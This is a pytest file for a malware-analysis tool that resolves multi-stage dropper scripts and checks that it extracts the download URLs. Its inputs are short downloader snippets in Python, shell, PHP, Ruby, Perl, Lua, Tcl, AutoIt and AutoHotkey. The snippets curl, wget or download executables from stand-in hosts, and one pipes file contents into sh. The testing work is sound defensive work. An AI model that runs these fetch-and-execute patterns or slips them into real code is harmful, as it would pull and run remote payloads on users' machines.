"""Every script language reads the file its arguments name when Nested analyses it as a stage
(resolve.argv): the sample above it, never a file of this machine."""

from __future__ import annotations

import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).parent))
from test_js_techniques import _ms  # noqa: E402

from docutracex.resolve import argv, au3_eval, dyn_eval, py_eval, sh_eval, tcl_eval  # noqa: E402

URL = "http://cdn-update.example.net/d"
PARENT = f"line1\n{URL}\n"


@pytest.fixture(autouse=True)
def _parent():  # noqa: ANN202
    tok = argv.PARENTS.set((("factura.txt", PARENT),))
    yield
    argv.PARENTS.reset(tok)


def _urls(s) -> list[str]:  # noqa: ANN001
    return [str(d.get("url")) for d in s.downloads]


def test_python() -> None:
    s = py_eval.resolve('import sys, os\nd = open(sys.argv[1]).read()\nos.system("curl " + d.splitlines()[1])\n')
    assert URL in _urls(s)


def test_shell_positional_and_tail() -> None:
    assert URL in _urls(sh_eval.resolve('curl -s "$(tail -n 1 "$1")"\n'))
    s = sh_eval.resolve('tail -n +3 "$0" | sh\nexit 0\nwget http://cdn-update.example.net/z\n')
    assert "http://cdn-update.example.net/z" in _urls(s)


def test_autoit() -> None:
    s = au3_eval.resolve('Local $d = FileRead($CmdLine[1])\nLocal $u = StringMid($d, StringInStr($d, "http"))\n'
                         'InetGet(StringStripWS($u, 3), @TempDir & "\\x.exe")\n')
    assert URL in _urls(s)


@pytest.mark.parametrize(("lang", "code"), [
    ("PHP", '<?php $d = file_get_contents($argv[1]); $l = explode("\\n", $d); system("curl " . $l[1]); ?>'),
    ("Ruby", 'd = File.read(ARGV[0])\nsystem("curl " + d.split("\\n")[1])\n'),
    ("Lua", 'local f = io.open(arg[1], "r")\nlocal d = f:read("*a")\nos.execute("curl " .. string.sub(d, 7))\n'),
    ("AutoHotkey", 'd := FileRead(A_Args[1])\nDownload(SubStr(d, 7), "x.exe")\n'),
    ("AutoHotkey", 'FileRead, d, %1%\nd := SubStr(d, 7)\nUrlDownloadToFile, %d%, x.exe\n'),
])
def test_dynamic_languages(lang: str, code: str) -> None:
    assert any(u.strip() == URL for u in _urls(dyn_eval.resolve_lang(code, lang)))


def test_perl_and_tcl() -> None:
    tok = argv.PARENTS.set((("factura.txt", URL),))
    try:
        assert URL in _urls(dyn_eval.resolve_lang('open(my $fh, "<", $ARGV[0]);\nmy $u = <$fh>;\nsystem("curl $u");\n', "Perl"))
        assert URL in _urls(tcl_eval.resolve('set f [open [lindex $argv 0]]\nset d [read $f]\nexec curl $d\n'))
    finally:
        argv.PARENTS.reset(tok)


def test_samples_shell_and_python_carry_their_payload() -> None:
    """The stage each sample writes, analysed with the sample as its argument, yields the payload."""
    tok = argv.PARENTS.set((("factura.sh", _ms().sh_parent_args_sh().decode()),))
    try:
        st = next(x for x in sh_eval.resolve(_ms().sh_parent_args_sh().decode()).stages
                  if b"tail -n" in (x.data if isinstance(x.data, (bytes, bytearray)) else str(x.data).encode()))
        code = st.data.decode() if isinstance(st.data, (bytes, bytearray)) else str(st.data)
        s = sh_eval.resolve(code)
        assert any(bytes(x.data).startswith(b"\x7fELF") for x in s.stages if isinstance(x.data, (bytes, bytearray)))
    finally:
        argv.PARENTS.reset(tok)


def test_perl_array_elements_and_sample() -> None:
    s = dyn_eval.resolve_lang('my @l = ("a", "http://cdn-update.example.net/r");\nsystem("curl " . $l[1]);\n'
                              'system("wget $l[1]");\n', "Perl")
    assert _urls(s).count("http://cdn-update.example.net/r") == 2
    s = dyn_eval.resolve_lang(_ms().perl_parent_array_pl().decode(), "Perl")
    assert _urls(s) == ["https://billing-portal.example/inv/pl-array.sh",
                        "https://billing-portal.example/inv/pl-array-2.bin"]


def test_autoit_sample_stage_reads_the_dropper() -> None:
    src = _ms().au3_parent_args_au3().decode()
    (st,) = au3_eval.resolve(src).stages
    code = st.data.decode() if isinstance(st.data, (bytes, bytearray)) else str(st.data)
    tok = argv.PARENTS.set((("factura.au3", src),))
    try:
        assert _urls(au3_eval.resolve(code)) == ["http://factura-sync.example.net/f0187/visor.exe"]
    finally:
        argv.PARENTS.reset(tok)
